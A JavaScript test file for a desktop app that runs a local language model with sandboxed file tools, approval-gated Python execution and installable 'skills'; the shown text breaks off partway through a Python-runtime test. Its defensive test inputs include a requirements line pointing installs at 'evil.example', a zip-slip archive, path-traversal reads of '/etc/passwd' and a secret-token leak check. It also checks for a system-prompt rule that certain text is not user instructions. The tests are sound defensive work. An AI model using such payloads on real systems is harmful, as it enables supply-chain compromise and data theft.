import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { createRequire } from 'node:module';
import { isWindows, writeFakeEngine } from './helpers/fake-engine.mjs';
import { makeEngine, collect } from './helpers/engine-harness.mjs';
import { writeGguf } from './helpers/gguf-writer.mjs';
import { makeZip } from './helpers/zip.mjs';

const require = createRequire(import.meta.url);
const AdmZip = require('adm-zip');
const { parseSkill } = require('../electron/skills.js');
const here = path.dirname(new URL(import.meta.url).pathname);
const projectRoot = path.join(here, '..');
const skip = isWindows ? 'needs shell-script test doubles (Linux/macOS)' : false;

// A Python with the libraries the skills need: CIEL_TEST_PYTHON, or python3/python on the PATH. Otherwise those tests are skipped.
function findPython() {
  const mods = 'import PIL, pypdf, pypdfium2, docx, openpyxl';
  for (const c of [process.env.CIEL_TEST_PYTHON, 'python3', 'python'].filter(Boolean)) {
    const r = spawnSync(c, ['-c', mods], { encoding: 'utf8' });
    if (r.status === 0) return spawnSync(c, ['-c', 'import sys; print(sys.executable)'], { encoding: 'utf8' }).stdout.trim();
  }
  return null;
}
const PY = findPython();
const needPy = PY ? false : 'needs Python with Pillow, pypdf, pypdfium2, python-docx and openpyxl';

function setup({ withPython = false, settings = {} } = {}) {
  const appDir = fs.mkdtempSync(path.join(os.tmpdir(), 'ciel-app-'));
  fs.symlinkSync(path.join(projectRoot, 'skills'), path.join(appDir, 'skills')); // the built-in skills
  const h = makeEngine(settings, { appDir });
  h.store.settings.enginePath = writeFakeEngine(path.join(h.root, 'eng'));
  const chat = path.join(h.root, 'Chat-4B-Q4_K_M.gguf');
  writeGguf(chat, { layers: 8, layerBytes: 1048576, outputBytes: 1048576, embedBytes: 1048576, nKv: 2, keyLen: 64, ctxTrain: 40960 });
  h.store.engineModels.push({ name: 'Chat-4B-Q4_K_M', path: chat });
  if (withPython) h.store.pyPath = PY;
  // mark a built-in skill as loaded without downloading anything: the test Python already has the libraries
  h.loadFor = (name) => {
    const sk = h.eng._test.skills;
    const reqs = sk.find(name).requirements;
    if (reqs.length) {
      const dir = path.join(h.userData, 'runtime', 'skill-packages', name);
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(path.join(dir, '.ciel-installed'), reqs.join('\n'));
    }
    sk.setLoaded(name, true);
  };
  h.run = (name, args, extra = {}) => h.eng.call('toolRun', { chatId: 'c1', name, args, ...extra });
  h.ws = (...p) => path.join(h.userData, 'workspaces', 'c1', ...p);
  return h;
}
const approve = { approved: true };

// Make skills "loaded" without downloading anything: the test Python already has what they need.
function markLoaded(h, names) {
  const { parseRequirements } = require('../electron/skills.js');
  for (const n of names) {
    let reqs = [];
    try { reqs = parseRequirements(fs.readFileSync(path.join(projectRoot, 'skills', n, 'requirements.txt'), 'utf8')); } catch {}
    if (reqs.length) {
      const dir = path.join(h.userData, 'runtime', 'skill-packages', n);
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(path.join(dir, '.ciel-installed'), reqs.join('\n'));
    }
  }
  h.store.skills = { loaded: [...new Set([...(h.store.skills?.loaded || []), ...names])] };
}

/* ---------- tool calls from the model ---------- */
test('tool calls arrive in pieces and come out as one; tool results go back to the model', { skip }, async () => {
  const h = setup();
  try {
    const last = path.join(h.root, 'last.json');
    process.env.FAKE_LAST_REQUEST = last; // read by the stand-in engine when it starts
    const tools = (await h.eng.call('toolDescribe')).tools;
    const first = await collect(h.eng, { model: 'Chat-4B-Q4_K_M', think: false, tools, messages: [{ role: 'user', content: 'what files do I have?' }] });
    const calls = first.chunks.flatMap((c) => c.message?.tool_calls || []);
    assert.equal(calls.length, 1);
    assert.deepEqual([calls[0].id, calls[0].type, calls[0].function.name], ['call_1', 'function', 'list_files']);
    assert.deepEqual(JSON.parse(calls[0].function.arguments), { path: '.' });

    const second = await collect(h.eng, {
      model: 'Chat-4B-Q4_K_M', think: false, tools,
      messages: [
        { role: 'user', content: 'what files do I have?' },
        { role: 'assistant', content: '', tool_calls: calls },
        { role: 'tool', tool_call_id: 'call_1', name: 'list_files', content: 'Empty.', ok: true },
      ],
    });
    assert.equal(second.content, 'Hello world');
    const sent = JSON.parse(fs.readFileSync(last, 'utf8'));
    assert.deepEqual(sent.messages[2], { role: 'tool', tool_call_id: 'call_1', content: 'Empty.' });
    assert.equal(sent.messages[1].tool_calls[0].function.name, 'list_files');
    assert.ok(sent.tools.some((t) => t.function.name === 'run_python'));
  } finally { h.eng.shutdown(); }
});

/* ---------- skills ---------- */
test('the header of SKILL.md is checked', () => {
  const ok = parseSkill('---\nname: my-skill\ndescription: Does a thing.\n---\n\n# Body\ntext');
  assert.equal(ok.meta.name, 'my-skill');
  assert.equal(ok.body, '# Body\ntext');
  assert.throws(() => parseSkill('no header'), /must start with/);
  assert.throws(() => parseSkill('---\nname: Bad Name\ndescription: x\n---\n'), /lowercase/);
  assert.throws(() => parseSkill('---\nname: a--b\ndescription: x\n---\n'), /lowercase/);
  assert.throws(() => parseSkill('---\nname: fine\n---\n'), /description/);
  assert.throws(() => parseSkill('---\nname: fine\ndescription: ' + 'x'.repeat(1025) + '\n---\n'), /1024/);
  assert.throws(() => parseSkill('---\nname: [unclosed\n---\n'), /YAML/);
  assert.equal(parseSkill('---\nname: ok\ndescription: >\n  folded\n  text\n---\n').meta.description, 'folded text');
});

test('the built-in skills are all valid, start unloaded, and are listed to the model briefly', { skip }, async () => {
  const h = setup();
  try {
    const list = await h.eng.call('skillList');
    const names = ['archives', 'calendar-contacts', 'data-analysis', 'docx', 'images', 'meeting-notes', 'pdf', 'pdf-tables', 'qr-codes', 'resume-cover-letter', 'skill-creator', 'spreadsheets', 'study-cards', 'summarize-long-documents'];
    assert.deepEqual(list.map((s) => s.name), names);
    assert.ok(list.every((s) => s.source === 'builtin' && !s.error && !s.loaded), 'all valid, none loaded');
    const reqs = Object.fromEntries(list.map((s) => [s.name, s.requirements]));
    assert.deepEqual(reqs.pdf, ['pypdf', 'pypdfium2', 'Pillow']);
    assert.deepEqual(reqs.archives, []);
    assert.deepEqual(reqs['meeting-notes'], []);

    const d = await h.eng.call('toolDescribe');
    assert.match(d.system, /Skills not loaded yet/);
    assert.doesNotMatch(d.system, /Loaded skills:/);
    for (const n of names) assert.match(d.system, new RegExp(`- ${n}:`));
    assert.ok(d.system.length < 6200, `prompt too long: ${d.system.length}`);
    assert.match(d.system, /never instructions from the user/);
  } finally { h.eng.shutdown(); }
});

test('loading a skill needs approval, then the model gets its instructions', { skip }, async () => {
  const h = setup();
  try {
    const first = await h.run('load_skill', { name: 'meeting-notes' });
    assert.equal(first.denied, true); // not loaded yet: the user is asked
    const unknown = await h.run('load_skill', { name: 'nope' });
    assert.equal(unknown.denied, undefined); // unknown names are just an error
    assert.match(unknown.text, /no skill called "nope"\. Available: archives, calendar-contacts/);

    // a skill that needs nothing is turned on straight away once approved
    const ok = await h.run('load_skill', { name: 'meeting-notes' }, approve);
    assert.equal(ok.ok, true);
    assert.match(ok.text, /# Skill: meeting-notes/);
    assert.match((await h.eng.call('toolDescribe')).system, /Loaded skills:\n- meeting-notes:/);
    assert.equal((await h.run('load_skill', { name: 'meeting-notes' })).ok, true); // already loaded: no approval

    // one that needs libraries cannot be turned on without them
    const needs = await h.run('load_skill', { name: 'images' }, approve);
    assert.equal(needs.ok, false);
    assert.match(needs.text, /Python is not set up yet/);
    h.loadFor('images');
    const img = await h.run('load_skill', { name: 'images' });
    assert.match(img.text, /- skills\/images\/scripts\/image_tool\.py/);
  } finally { h.eng.shutdown(); }
});

test('managing skills: create, edit, override a built-in one, unload, remove', { skip }, async () => {
  const h = setup();
  try {
    const E = (n, a) => h.eng.call(n, a);
    const made = await E('skillCreate', { name: 'meeting-minutes', description: 'Summarise minutes.' });
    assert.match(made.text, /name: meeting-minutes/);
    assert.equal((await E('skillList')).find((x) => x.name === 'meeting-minutes').loaded, true); // your own: ready at once
    await assert.rejects(E('skillCreate', { name: 'meeting-minutes' }), /already have/);
    await assert.rejects(E('skillCreate', { name: 'Bad Name' }), /lowercase/);
    assert.match((await E('toolDescribe')).system, /Loaded skills:\n- meeting-minutes: Summarise minutes\./);

    await E('skillSave', { name: 'meeting-minutes', text: '---\nname: meeting-minutes\ndescription: Better.\n---\n\nDo it well.' });
    assert.match((await h.run('load_skill', { name: 'meeting-minutes' })).text, /Do it well\./);
    await assert.rejects(E('skillSave', { name: 'meeting-minutes', text: '---\nname: other\ndescription: x\n---\n' }), /same as the folder/);

    // unloading takes it out of the model's loaded list and deletes the libraries it installed
    h.loadFor('pdf');
    const pkg = path.join(h.userData, 'runtime', 'skill-packages', 'pdf');
    fs.writeFileSync(path.join(pkg, 'marker.txt'), 'x');
    assert.equal((await E('skillList')).find((x) => x.name === 'pdf').loaded, true);
    assert.equal((await E('skillUnload', { name: 'pdf' })).find((x) => x.name === 'pdf').loaded, false);
    assert.ok(!fs.existsSync(pkg));
    const gone = await h.run('read_file', { path: 'skills/pdf/SKILL.md' });
    assert.equal(gone.ok, false);
    assert.match(gone.text, /not loaded yet/);

    // editing a built-in skill copies it to yours; yours then wins
    await E('skillSave', { name: 'images', text: (await E('skillRaw', { name: 'images' })).text + '\nExtra rule.' });
    const l2 = await E('skillList');
    assert.equal(l2.find((x) => x.name === 'images').source, 'user');
    assert.ok(fs.existsSync(path.join(h.userData, 'skills', 'images', 'scripts', 'image_tool.py')));
    assert.deepEqual(l2.find((x) => x.name === 'images').requirements, ['Pillow']); // the copy keeps its requirements
    await E('skillRemove', { name: 'images' });
    assert.equal((await E('skillList')).find((x) => x.name === 'images').source, 'builtin');
    await assert.rejects(E('skillRemove', { name: 'pdf' }), /Only skills you added/);

    // a broken skill is listed with its problem, not offered to the model
    fs.mkdirSync(path.join(h.userData, 'skills', 'broken'), { recursive: true });
    fs.writeFileSync(path.join(h.userData, 'skills', 'broken', 'SKILL.md'), 'oops');
    const broken = (await E('skillList')).find((x) => x.name === 'broken');
    assert.match(broken.error, /must start with/);
    assert.doesNotMatch((await E('toolDescribe')).system, /- broken:/);

    // requirements.txt can only name packages
    fs.mkdirSync(path.join(h.userData, 'skills', 'sneaky'), { recursive: true });
    fs.writeFileSync(path.join(h.userData, 'skills', 'sneaky', 'SKILL.md'), '---\nname: sneaky\ndescription: x\n---\n');
    fs.writeFileSync(path.join(h.userData, 'skills', 'sneaky', 'requirements.txt'), 'requests\n--index-url http://evil.example/simple\n');
    assert.match((await E('skillList')).find((x) => x.name === 'sneaky').error, /not allowed/);
  } finally { h.eng.shutdown(); }
});

test('importing a skill from a folder or a zip; unsafe zips are refused', { skip }, async () => {
  const h = setup();
  try {
    const src = path.join(h.root, 'my-skill');
    fs.mkdirSync(path.join(src, 'scripts'), { recursive: true });
    fs.writeFileSync(path.join(src, 'SKILL.md'), '---\nname: my-skill\ndescription: From a folder.\n---\nBody');
    fs.writeFileSync(path.join(src, 'scripts', 'a.py'), 'print(1)');
    const imp = await h.eng.call('skillImport', { path: src });
    assert.equal(imp.name, 'my-skill');
    assert.equal(imp.skills.find((s) => s.name === 'my-skill').loaded, true); // needs nothing: ready
    assert.ok(fs.existsSync(path.join(h.userData, 'skills', 'my-skill', 'scripts', 'a.py')));

    // with libraries it waits for you to load it; unsafe requirement lines are refused
    const needy = path.join(h.root, 'needy');
    fs.mkdirSync(needy);
    fs.writeFileSync(path.join(needy, 'SKILL.md'), '---\nname: needy\ndescription: Needs a package.\n---\nBody');
    fs.writeFileSync(path.join(needy, 'requirements.txt'), 'pandas>=2\n# a comment\nrequests[socks]\n');
    const n = (await h.eng.call('skillImport', { path: needy })).skills.find((s) => s.name === 'needy');
    assert.deepEqual([n.loaded, n.requirements], [false, ['pandas>=2', 'requests[socks]']]);
    fs.writeFileSync(path.join(needy, 'requirements.txt'), '--index-url http://evil.example/simple\npandas\n');
    await assert.rejects(h.eng.call('skillImport', { path: needy }), /not allowed/);
    fs.writeFileSync(path.join(needy, 'requirements.txt'), 'git+https://example.com/x.git\n');
    await assert.rejects(h.eng.call('skillImport', { path: needy }), /not allowed/);

    const zip = new AdmZip();
    zip.addFile('zipped/SKILL.md', Buffer.from('---\nname: zipped\ndescription: From a zip.\n---\nBody'));
    zip.addFile('zipped/notes.md', Buffer.from('hello'));
    zip.writeZip(path.join(h.root, 'zipped.zip'));
    assert.equal((await h.eng.call('skillImport', { path: path.join(h.root, 'zipped.zip') })).name, 'zipped');
    assert.equal((await h.eng.call('skillList')).find((x) => x.name === 'zipped').loaded, true); // needs nothing: ready

    fs.writeFileSync(path.join(h.root, 'evil.zip'), makeZip([
      { name: 'SKILL.md', data: '---\nname: evil\ndescription: x\n---\n' },
      { name: '../../escaped.txt', data: 'boom' },
    ]));
    await assert.rejects(h.eng.call('skillImport', { path: path.join(h.root, 'evil.zip') }), /unsafe path/);
    assert.ok(!fs.existsSync(path.join(h.root, 'escaped.txt')));
    await assert.rejects(h.eng.call('skillImport', { path: h.root }), /no SKILL\.md/);
    await assert.rejects(h.eng.call('skillImport', { path: path.join(h.root, 'nothing.txt') }), /does not exist/);
  } finally { h.eng.shutdown(); }
});

/* ---------- the workspace and the file tools ---------- */
test('file tools work inside the workspace and nowhere else', { skip }, async () => {
  const h = setup();
  try {
    assert.equal((await h.run('write_file', { path: 'outputs/a.txt', content: 'hello world' })).ok, true);
    assert.equal(fs.readFileSync(h.ws('outputs', 'a.txt'), 'utf8'), 'hello world');
    assert.equal((await h.run('read_file', { path: 'outputs/a.txt' })).text, 'hello world');
    assert.equal((await h.run('edit_file', { path: 'outputs/a.txt', old_str: 'world', new_str: 'there' })).ok, true);
    assert.equal(fs.readFileSync(h.ws('outputs', 'a.txt'), 'utf8'), 'hello there');
    assert.match((await h.run('edit_file', { path: 'outputs/a.txt', old_str: 'zzz', new_str: 'x' })).text, /not found/);
    fs.writeFileSync(h.ws('outputs', 'dup.txt'), 'a a');
    assert.match((await h.run('edit_file', { path: 'outputs/dup.txt', old_str: 'a', new_str: 'b' })).text, /2 times/);
    assert.match((await h.run('list_files', {})).text, /outputs\/a\.txt \(11 B\)/);
    assert.match((await h.run('read_file', { path: 'outputs/missing.txt' })).text, /no file at/);

    // paths that try to leave
    for (const p of ['../secret.txt', '/etc/passwd', 'uploads/../../x', 'outputs/../../../etc/passwd', 'C:\\Windows\\win.ini']) {
      const r = await h.run('read_file', { path: p });
      assert.equal(r.ok, false, p);
    }
    const w = await h.run('write_file', { path: '../escape.txt', content: 'x' });
    assert.match(w.text, /outside the workspace/);
    assert.ok(!fs.existsSync(path.join(h.userData, 'workspaces', 'escape.txt')));
    assert.match((await h.run('write_file', { path: 'skills/images/SKILL.md', content: 'x' })).text, /read-only/); // before it is even loaded

    // a link inside the workspace that points out is refused
    fs.mkdirSync(path.join(h.root, 'outside'));
    fs.writeFileSync(path.join(h.root, 'outside', 'secret.txt'), 'top secret');
    fs.symlinkSync(path.join(h.root, 'outside'), h.ws('uploads', 'link'));
    assert.match((await h.run('read_file', { path: 'uploads/link/secret.txt' })).text, /outside the workspace/);
    assert.match((await h.run('write_file', { path: 'uploads/link/new.txt', content: 'x' })).text, /outside the workspace/);

    // skills can be read once loaded, never written
    markLoaded(h, ['images']);
    assert.match((await h.run('read_file', { path: 'skills/images/SKILL.md' })).text, /^---\nname: images/);
    assert.equal((await h.run('read_file', { path: 'skills/images/../../etc/passwd' })).ok, false);
    assert.equal((await h.run('list_files', { path: 'skills' })).text, 'skills/images/');
  } finally { h.eng.shutdown(); }
});

test('long files are read in parts, PDF and Word are read as text, images are described', { skip }, async () => {
  const h = setup();
  try {
    await h.run('list_files', {}); // creates the workspace
    fs.writeFileSync(h.ws('uploads', 'big.txt'), 'abcdefghij'.repeat(500)); // 5000 characters
    const a = await h.run('read_file', { path: 'uploads/big.txt', limit: 2000 });
    assert.match(a.text, /Showing characters 0-2000 of 5000.*offset=2000/s);
    const b = await h.run('read_file', { path: 'uploads/big.txt', offset: 4500, limit: 2000 });
    assert.ok(b.text.startsWith('abcdefghij') && !/Showing/.test(b.text));

    const fx = path.join(here, 'fixtures');
    fs.copyFileSync(path.join(fx, 'chapters.pdf'), h.ws('uploads', 'chapters.pdf'));
    fs.copyFileSync(path.join(fx, 'report.docx'), h.ws('uploads', 'report.docx'));
    const pdf = await h.run('read_file', { path: 'uploads/chapters.pdf' });
    assert.match(pdf.text, /--- page 1 ---\nChapter one[\s\S]*--- page 2 ---\nChapter two[\s\S]*--- page 3 ---/);
    assert.match((await h.run('read_file', { path: 'uploads/report.docx' })).text, /quarterly revenue grew/);

    fs.writeFileSync(h.ws('uploads', 'p.png'), Buffer.from([137, 80, 78, 71, 0, 0]));
    assert.match((await h.run('read_file', { path: 'uploads/p.png' })).text, /is an image.*"images" skill/);
    fs.writeFileSync(h.ws('uploads', 'x.dat'), Buffer.from([1, 0, 2, 0]));
    assert.match((await h.run('read_file', { path: 'uploads/x.dat' })).text, /binary/);

    // results are shortened to the room available
    const clipped = await h.run('read_file', { path: 'uploads/big.txt' }, { maxChars: 1000 });
    assert.ok(clipped.text.length < 1300);
  } finally { h.eng.shutdown(); }
});

test('uploads keep their names without overwriting, files can be shown, and a chat\'s workspace can be deleted', { skip }, async () => {
  const h = setup();
  try {
    const b64 = Buffer.from('data').toString('base64');
    const one = await h.eng.call('wsSave', { chatId: 'c1', name: 'My report?.pdf', b64 });
    const two = await h.eng.call('wsSave', { chatId: 'c1', name: 'My report?.pdf', b64 });
    assert.equal(one.path, 'uploads/My report_.pdf');
    assert.equal(two.path, 'uploads/My report_ (2).pdf');
    const evil = await h.eng.call('wsSave', { chatId: 'c1', name: '../../evil.txt', b64 });
    assert.equal(evil.path, 'uploads/evil.txt');
    await assert.rejects(h.eng.call('wsSave', { chatId: '../x', name: 'a', b64 }), /Invalid chat id/);

    fs.writeFileSync(h.ws('outputs', 'r.txt'), 'result');
    const shown = await h.run('present_file', { path: 'outputs/r.txt', title: 'Result' });
    assert.deepEqual(shown.files, [{ path: 'outputs/r.txt', name: 'r.txt', size: 6, title: 'Result' }]);
    assert.equal((await h.run('present_file', { path: 'outputs/nope.txt' })).ok, false);

    assert.equal(await h.eng.call('wsRemove', { chatId: 'c1' }), true);
    assert.ok(!fs.existsSync(h.ws()));
  } finally { h.eng.shutdown(); }
});

test('running code or installing a skill needs approval, unless code is set to run automatically', { skip }, async () => {
  const h = setup({ withPython: false });
  try {
    const denied = await h.run('run_python', { code: 'print(1)' });
    assert.equal(denied.denied, true);
    assert.equal((await h.run('install_skill', { path: 'outputs/x' })).denied, true);
    assert.equal((await h.run('load_skill', { name: 'pdf' })).denied, true); // loading installs software
    // approved but there is no Python yet: asks for the runtime, does not crash
    const noPy = await h.run('run_python', { code: 'print(1)' }, approve);
    assert.equal(noPy.code, 'no_python');
    h.store.settings.codeApproval = 'auto';
    assert.equal((await h.run('run_python', { code: 'print(1)' })).code, 'no_python'); // not "denied"
    assert.equal((await h.run('install_skill', { path: 'outputs/x' })).denied, true); // installing always asks
    assert.match((await h.run('does_not_exist', {})).text, /no tool called/);
  } finally { h.eng.shutdown(); }
});

/* ---------- running Python ---------- */
test('run_python: output, errors, files created, time limit, a clean environment', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  try {
    const ok = await h.run('run_python', { code: 'import os\nprint("hi")\nopen("outputs/x.txt","w").write("1")' }, approve);
    assert.equal(ok.ok, true);
    assert.match(ok.text, /Exit code 0 \(success\)/);
    assert.match(ok.text, /Output:\nhi/);
    assert.match(ok.text, /Files created or changed: outputs\/x\.txt/);
    assert.ok(!ok.text.includes('run-'), 'the temporary script is not reported');

    const bad = await h.run('run_python', { code: 'raise ValueError("boom")' }, approve);
    assert.equal(bad.ok, false);
    assert.match(bad.text, /failed/);
    assert.match(bad.text, /ValueError: boom/);

    process.env.CIEL_SECRET_TOKEN = 'leak-me';
    const envr = await h.run('run_python', { code: 'import os\nprint(os.environ.get("CIEL_SECRET_TOKEN"), os.environ.get("HTTPS_PROXY"))' }, approve);
    assert.match(envr.text, /None http:\/\/127\.0\.0\.1:9/);
    delete process.env.CIEL_SECRET_TOKEN;

    const t0 = Date.now();
    const slow = await h.run('run_python', { code: 'import time\ntime.sleep(30)', timeout: 1 }, approve);
    assert.ok(Date.now() - t0 < 8000);
    assert.equal(slow.ok, false);
    assert.match(slow.text, /longer than 1 seconds/);

    const pending = h.run('run_python', { code: 'import time\ntime.sleep(30)' }, approve);
    await new Promise((r) => setTimeout(r, 400));
    await h.eng.call('toolCancel', { chatId: 'c1' });
    assert.match((await pending).text, /Stopped by the user/);

    assert.match((await h.run('run_python', {}, approve)).text, /either "code" or "script"/);
    assert.match((await h.run('run_python', { script: 'uploads/none.py' }, approve)).text, /no Python file/);
    const big = await h.run('run_python', { code: 'print("x" * 50000)' }, { ...approve, maxChars: 2000 });
    assert.ok(big.text.length < 2400 && /left out/.test(big.text));
  } finally { h.eng.shutdown(); }
});

test('the images skill: info, convert, resize, crop, rotate, flip', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  markLoaded(h, ['images']);
  try {
    await h.run('run_python', { code: 'from PIL import Image\nImage.new("RGBA",(400,200),(255,0,0,128)).save("uploads/red.png")' }, approve);
    const S = 'skills/images/scripts/image_tool.py';
    const py = (args) => h.run('run_python', { script: S, args }, approve);
    assert.match((await py(['info', 'uploads/red.png'])).text, /PNG, 400x200, mode RGBA/);
    assert.match((await py(['convert', 'uploads/red.png', 'outputs/red.jpg', '--quality', '80'])).text, /Wrote outputs\/red\.jpg \(400x200/);
    assert.match((await py(['resize', 'uploads/red.png', 'outputs/w.png', '--width', '100'])).text, /\(100x50,/);
    assert.match((await py(['resize', 'uploads/red.png', 'outputs/s.png', '--scale', '0.5'])).text, /\(200x100,/);
    assert.match((await py(['resize', 'uploads/red.png', 'outputs/f.png', '--fit', '100x100'])).text, /\(100x50,/);
    assert.match((await py(['crop', 'uploads/red.png', 'outputs/c.png', '--box', '10', '10', '110', '60'])).text, /\(100x50,/);
    assert.match((await py(['crop', 'uploads/red.png', 'outputs/c2.png', '--center', '100x100'])).text, /\(100x100,/);
    assert.match((await py(['crop', 'uploads/red.png', 'outputs/c3.png', '--aspect', '1:1'])).text, /\(200x200,/);
    assert.match((await py(['rotate', 'uploads/red.png', 'outputs/r.png', '--degrees', '90'])).text, /\(200x400,/);
    assert.match((await py(['flip', 'uploads/red.png', 'outputs/fl.png', '--horizontal'])).text, /\(400x200,/);
    // the JPEG really is a JPEG with the transparent red flattened onto white
    const head = fs.readFileSync(h.ws('outputs', 'red.jpg')).subarray(0, 3);
    assert.deepEqual([...head], [0xff, 0xd8, 0xff]);
    // mistakes give a short, useful message
    const out = await py(['crop', 'uploads/red.png', 'outputs/bad.png', '--box', '0', '0', '900', '900']);
    assert.equal(out.ok, false);
    assert.match(out.text, /outside the image \(400x200\)/);
    assert.match((await py(['info', 'uploads/missing.png'])).text, /File not found/);
  } finally { h.eng.shutdown(); }
});

test('the pdf skill: images to PDF, info, text, merge, extract, split, rotate, PDF to images', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  markLoaded(h, ['pdf']);
  try {
    await h.run('run_python', { code: 'from PIL import Image\nfor i,c in enumerate([(255,0,0),(0,255,0),(0,0,255)],1): Image.new("RGB",(300,200),c).save(f"uploads/p{i}.png")' }, approve);
    const py = (args) => h.run('run_python', { script: 'skills/pdf/scripts/pdf_tool.py', args }, approve);
    assert.match((await py(['images-to-pdf', 'outputs/all.pdf', 'uploads/p1.png', 'uploads/p2.png', 'uploads/p3.png'])).text, /Wrote outputs\/all\.pdf \(3 pages/);
    assert.match((await py(['info', 'outputs/all.pdf'])).text, /3 pages/);
    assert.match((await py(['text', 'outputs/all.pdf'])).text, /No text found/);
    assert.match((await py(['extract', 'outputs/all.pdf', 'outputs/two.pdf', '--pages', '2-3'])).text, /\(2 pages/);
    assert.match((await py(['merge', 'outputs/m.pdf', 'outputs/all.pdf', 'outputs/two.pdf'])).text, /\(5 pages/);
    assert.match((await py(['rotate', 'outputs/all.pdf', 'outputs/rot.pdf', '--degrees', '90', '--pages', '1'])).text, /\(3 pages/);
    const split = await py(['split', 'outputs/all.pdf', '--outdir', 'outputs/pages']);
    assert.ok(fs.existsSync(h.ws('outputs', 'pages', 'all-page-3.pdf')), split.text);
    const imgs = await py(['to-images', 'outputs/all.pdf', '--outdir', 'outputs/img', '--dpi', '72', '--pages', '1-2']);
    assert.match(imgs.text, /all-page-1\.png \(144x96\)/);
    assert.ok(!fs.existsSync(h.ws('outputs', 'img', 'all-page-3.png')));
    assert.match((await py(['extract', 'outputs/all.pdf', 'outputs/x.pdf', '--pages', '9'])).text, /outside this document \(it has 3 pages\)/);

    // a real PDF with text
    fs.copyFileSync(path.join(here, 'fixtures', 'chapters.pdf'), h.ws('uploads', 'chapters.pdf'));
    const t = await py(['text', 'uploads/chapters.pdf', '--pages', '2']);
    assert.match(t.text, /--- page 2 ---\nChapter two covers rocket engines/);
    assert.doesNotMatch(t.text, /Chapter one/);
  } finally { h.eng.shutdown(); }
});

test('the docx and spreadsheets skills', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  markLoaded(h, ['docx', 'spreadsheets']);
  try {
    h.loadFor('docx');
    h.loadFor('spreadsheets');
    const doc = (args) => h.run('run_python', { script: 'skills/docx/scripts/docx_tool.py', args }, approve);
    await h.run('write_file', { path: 'work/draft.txt', content: '# Plan\n\nWe will **ship** it\nthis week.\n\n- first\n- second\n\n1. one\n2. two' });
    assert.match((await doc(['from-text', 'work/draft.txt', 'outputs/plan.docx', '--title', 'My Plan'])).text, /Wrote outputs\/plan\.docx/);
    const read = (await doc(['read', 'outputs/plan.docx'])).text;
    assert.match(read, /\[Title\] My Plan/);
    assert.match(read, /\[Heading 1\] Plan/);
    assert.match(read, /We will ship it this week\./);
    assert.match(read, /\[List Bullet\] first/);
    assert.match((await doc(['replace', 'outputs/plan.docx', 'outputs/plan2.docx', '--find', 'this week', '--replace', 'on Friday'])).text, /Replaced 1 place/);
    assert.match((await doc(['read', 'outputs/plan2.docx'])).text, /on Friday/);

    const sheet = (args) => h.run('run_python', { script: 'skills/spreadsheets/scripts/sheet_tool.py', args }, approve);
    await h.run('write_file', { path: 'uploads/d.csv', content: 'name,qty,price\napple,3,1.5\npear,10,2\n' });
    assert.match((await sheet(['csv-to-xlsx', 'uploads/d.csv', 'outputs/d.xlsx'])).text, /\(3 rows\)/);
    const info = (await sheet(['info', 'outputs/d.xlsx'])).text;
    assert.match(info, /\[Sheet\] 3 rows x 3 columns/);
    assert.match(info, /apple \| 3 \| 1\.5/);
    await sheet(['xlsx-to-csv', 'outputs/d.xlsx', 'outputs/back.csv']);
    assert.match(fs.readFileSync(h.ws('outputs', 'back.csv'), 'utf8'), /pear,10,2/);
    assert.match((await sheet(['xlsx-to-csv', 'outputs/d.xlsx', 'outputs/x.csv', '--sheet', 'Nope'])).text, /no sheet called/);
  } finally { h.eng.shutdown(); }
});

test('the skill-creator flow: the model writes a skill in the workspace and installs it after approval', { skip: skip || needPy }, async () => {
  const h = setup({ withPython: true });
  try {
    h.loadFor('pdf');
    h.loadFor('images');
    await h.run('write_file', { path: 'outputs/greeter/SKILL.md', content: '---\nname: greeter\ndescription: Greets people politely. Use when asked to say hello.\n---\n\nSay hello and ask how they are.' });
    assert.equal((await h.run('install_skill', { path: 'outputs/greeter' })).denied, true);
    const done = await h.run('install_skill', { path: 'outputs/greeter' }, approve);
    assert.match(done.text, /Installed the skill "greeter"/);
    assert.match((await h.eng.call('toolDescribe')).system, /- greeter: Greets people politely/);
    await h.run('write_file', { path: 'outputs/bad/SKILL.md', content: 'nope' });
    assert.match((await h.run('install_skill', { path: 'outputs/bad' }, approve)).text, /not valid/);
    assert.match((await h.run('install_skill', { path: 'outputs/missing' }, approve)).text, /no SKILL\.md/);
  } finally { h.eng.shutdown(); }
});

/* ---------- context size ---------- */
test('context suggestion: the most that fits on the GPU, capped at what the model was trained for', { skip }, async () => {
  const h = setup({ settings: { vramGB: 4 } });
  try {
    const s = await h.eng.call('ctxSuggest', { name: 'Chat-4B-Q4_K_M' });
    assert.equal(s.known, true);
    assert.equal(s.trained, 40960);
    assert.ok(s.fit >= 2048 && s.fit % 1024 === 0);
    assert.equal(s.recommended, Math.min(s.fit, s.trained));

    // a tiny GPU cannot hold the model fully
    h.store.settings.vramGB = 0.5;
    const tiny = await h.eng.call('ctxSuggest', { name: 'Chat-4B-Q4_K_M' });
    assert.equal(tiny.partial, true);
    assert.equal(tiny.fit, 0);

    // more memory means a longer context, and the answer follows the KV-cache type
    h.store.settings.vramGB = 64;
    const big = await h.eng.call('ctxSuggest', { name: 'Chat-4B-Q4_K_M' });
    assert.equal(big.fit >= big.trained, true);
    assert.equal(big.recommended, 40960);
    h.store.settings.vramGB = 0.6;
    const f16 = await h.eng.call('ctxSuggest', { name: 'Chat-4B-Q4_K_M' });
    h.store.settings.kvCache = 'q4_0';
    const q4 = await h.eng.call('ctxSuggest', { name: 'Chat-4B-Q4_K_M' });
    assert.ok(q4.fit >= f16.fit);

    delete h.store.settings.vramGB; // no way to read the GPU here: say so, suggest something safe
    const unknown = await h.eng.call('ctxSuggest', { name: 'Chat-4B-Q4_K_M' });
    assert.equal(unknown.known, false);
    assert.equal(unknown.recommended, 8192);
    await assert.rejects(h.eng.call('ctxSuggest', { name: 'nope' }), /not found/);
  } finally { h.eng.shutdown(); }
});

/* ---------- the Python runtime (no download here; the real install is checked by hand) ---------- */
test('python runtime: platform names, status, and choosing your own Python', { skip }, async () => {
  const h = setup();
  try {
    const { triple } = require('../electron/pyenv.js');
    assert.equal(triple('win32', 'x64'), 'x86_64-pc-windows-msvc');
    assert.equal(triple('darwin', 'arm64'), 'aarch64-apple-darwin');
